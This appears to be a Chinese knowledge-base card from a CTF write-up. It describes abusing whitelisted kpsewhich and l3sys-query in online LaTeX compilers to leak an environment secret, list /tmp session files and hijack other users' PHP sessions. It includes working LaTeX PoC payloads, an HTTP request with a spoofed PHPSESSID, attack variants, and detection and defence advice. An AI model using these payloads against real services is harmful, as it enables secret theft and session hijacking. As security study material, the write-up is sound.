---
id: web-generic-latex-restricted-shell-escape-env-dir-session-hijack
title: 受限 shell-escape 白名单下的 LaTeX 信息收集：kpsewhich 读环境变量、l3sys-query 列目录，枚举 sess_ 会话文件接管
type: scenario
domain: web
path: web/generic/latex
technique: restricted-shell-escape-kpsewhich-l3sysquery-session-hijack
tags:
- latex
- pdflatex
- shell-escape
- kpsewhich
- l3sys-query
- catchfile
- verbatiminput
- session-hijack
- info-disclosure
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: verifier-V1028
  verified_at: '2026-12-10T06:28:41+08:00'
  notes: 已对照原文与图 03/04 核对：shell_escape_commands 白名单含 kpsewhich/l3sys-query，CatchFileDef 管道取 kpsewhich -expand-var=$SERVER_KEY 读出 3c8ea8...，verbatiminput 管道 l3sys-query ls 列出 sess_ 会话文件，以 sess id 作 PHPSESSID 命中缓存 PDF 得 flag，均与原文一致；Host research.cybr.club 由截图 cookie 域佐证。未复现 l3sys-query 版本依赖，PoC 未执行。
url: /docs/web/generic/latex/web-generic-latex-restricted-shell-escape-env-dir-session-hijack/
draft: false
kb_aliases:
- kpsewhich 读环境变量
- l3sys-query 列目录
- CatchFileDef 管道命令
- verbatiminput 管道
- LaTeX 会话文件枚举
- sess_ 会话劫持
- shell_escape_commands 白名单信息收集
---

## 一句话结论

当在线 LaTeX 编译服务把 `shell_escape` 设为 `p`（仅允许 `shell_escape_commands` 白名单）时，`kpsewhich` 与 `l3sys-query` 这类"只读"白名单程序仍可被 `\CatchFileDef{|...}`、`\verbatiminput{|...}` 管道调用：前者用 `-expand-var=$SERVER_KEY` 把环境变量（本案为解密会话数据的服务端密钥）打印到 PDF，后者用 `ls` 列出 `/tmp` 目录，暴露 `sess_<id>` 会话文件名；把这些 sess id 直接当作自己的 `PHPSESSID` 即可劫持他人会话，让服务返回其缓存 PDF 中的 flag——全程无需真正的 `\write18` 命令执行。

## 原理

- `shell_escape=p` 只允许执行白名单内的二进制（`kpsewhich`、`l3sys-query`、`bibtex`、`makeindex`、`mpost` 等）。检测方通常只关注 mpost/repstopdf 等可写文件、可注入参数的条目，而把 kpsewhich/l3sys-query 视为无害查询工具。
- **kpsewhich 读环境变量**：`kpsewhich -expand-var=$SERVER_KEY` 会对参数做变量展开，`$VAR` 形式会解析为环境变量值并原样输出；用 `\CatchFileDef{\key}{|kpsewhich -expand-var=$SERVER_KEY}{}` 把命令输出装进宏 `\key`，再排版进 PDF，即可在生成的 PDF 里读到 `SERVER_KEY`。
- **l3sys-query 列目录**：l3sys-query 是 TeX Live 提供的 Perl 脚本，`l3sys-query ls --sort d` 等价于列目录（按日期排序）；`\verbatiminput{|l3sys-query ls --sort d}` 会把 `/tmp`（编译服务的当前工作目录）下的文件名原样排版进 PDF。
- **会话文件枚举到劫持**：PHP 默认 `session.save_path=/tmp`，会话文件名为 `sess_<PHPSESSID>`；目录列表直接给出所有活动会话 id 以及服务自用的 `<uuid>.tex.enc/.pdf.enc` 缓存。把这些 `sess_xxx` 的后缀作为 `PHPSESSID` cookie 发送，服务端 `session_start()` 载入的是受害者会话：其 `$_SESSION['uuid']` 指向受害者已编译的 PDF/LaTeX 缓存，`compile.php` 命中缓存后直接回显该 PDF——flag 随他人文档一起泄露。
- **为什么成立**：白名单只限制"能执行哪些程序"，未限制这些程序的"信息输出面"；而 LaTeX 的管道输入（`\CatchFileDef`/`\verbatiminput` 的 `|command`）本身就是为把外部命令输出读入文档设计的。服务端又把"会话 id 即文件名"的 PHP 会话放在可被列出的目录里，两处信息泄露叠加即可横取他人数据（本案甚至不需要用泄露的 SERVER_KEY 解密，直接劫持更省事）。

## 触发条件

- 在线 LaTeX 编译服务开启受限 shell escape（`shell_escape=p`），白名单包含 `kpsewhich` 或 `l3sys-query`（TeX Live 常见默认）。
- 用户 LaTeX 内容可执行 `\write18` 白名单程序，且能用 `\CatchFileDef`/`\verbatiminput` 的管道形式捕获输出。
- PHP 会话文件位于可被列举的目录（默认 `/tmp`），服务按 PHPSESSID 直接读取会话且无绑定校验。
- 受害会话已编译过含敏感内容的文档（缓存命中直接返回）。

## 利用步骤

1. 确认 shell escape 受限但白名单可执行：提交 `\immediate\write18{kpsewhich --version}` 或用 `\verbatiminput{|kpsewhich --version}` 观察编译输出。
2. 读环境变量：
   ```latex
   \documentclass{article}
   \usepackage{catchfile}
   \begin{document}
   \CatchFileDef{\key}{|kpsewhich -expand-var=$SERVER_KEY}{}
   The key is: \key
   \end{document}
   ```
   编译后在 PDF 中读出服务端密钥（本案 `3c8ea83a...`）。
3. 列目录：`\verbatiminput{|l3sys-query ls --sort d}`，从 PDF 中得到 `/tmp` 下的 `sess_<id>`、`<uuid>.tex.enc`、`<uuid>.pdf.enc` 清单。
4. 把任一 `sess_<id>` 的 `<id>` 设为浏览器的 `PHPSESSID`，重新访问/编译首页或 `compile.php`，命中该会话的缓存 PDF，读取其中的 flag/文档内容。
5. 若缓存未命中，也可用步骤 2 得到的 SERVER_KEY 解密自己会话中泄露的密文，或直接 `\input`/`attachfile` 读取会话文件内容（本案此路只得到 uuid 密文）。

## PoC

```latex
% 1) 读环境变量（kpsewhich 白名单）
\documentclass{article}
\usepackage{catchfile}
\begin{document}
\CatchFileDef{\key}{|kpsewhich -expand-var=$SERVER_KEY}{}
The key is: \key
\end{document}
```

```latex
% 2) 列 /tmp，得到 sess_<id> 清单
\documentclass{article}
\usepackage{verbatim}
\begin{document}
\verbatiminput{|l3sys-query ls --sort d}
\end{document}
```

```http
GET / HTTP/1.1
Host: research.cybr.club
Cookie: PHPSESSID=<从目录列表得到的 sess_ 后缀>
```

（会话 id 为占位示意，未执行文中请求。）

## 变体与关联

- 白名单程序变体：`bibtex8` 可读 `.bib`/`.aux`、`makeindex` 可读 `.idx`、`extractbb` 读图形元数据；重点找"能输出文件/变量内容"的条目。
- 捕获方式变体：`\input{|cmd}`、`\openin`+`\read`、`\immediate\write18{cmd > file}` 后 `\input{file}`；`\CatchFileDef` 适合二进制/长输出。
- 会话侧变体：session.save_path 可写时可 session 注入（写入 `sess_<id>` 内容）；id 可预测/固定时配合 session fixation。
- 关联：受限 `shell_escape_commands` 白名单的 mpost 参数注入 RCE 见 [[web-generic-latex-write18-shell-escape-mpost-rce]]（本卡不追求 RCE，而是用只读白名单程序做信息泄露 + 会话劫持）；LaTeX 任意文件读取见 [[web-generic-latex-input-read-arbitrary-file-read]]。
- 局限：kpsewhich 的 `-expand-var=$VAR` 行为依赖 TeX Live 版本与变量展开规则；l3sys-query 需 TeX Live 2023+；会话劫持要求目标会话仍有效且服务未绑定 UA/IP。

## 检测与防御

- 检测：LaTeX 源出现 `\CatchFileDef`/`\verbatiminput`/`\input` 的管道调用、`kpsewhich -expand-var=$`、`l3sys-query ls`；编译服务 PDF 中出现环境变量/目录列表内容；同一 PHPSESSID 来源突变。
- 防御：`shell_escape=f` 完全关闭，或白名单剔除 kpsewhich/l3sys-query 等查询类程序；禁用管道的 `|command` 输入（openout_any/管道限制）；会话 id 绑定 UA/IP、短时效、`session.use_strict_mode`、save_path 移出可列举目录；编译服务与本机会话隔离（容器/一次性目录）。
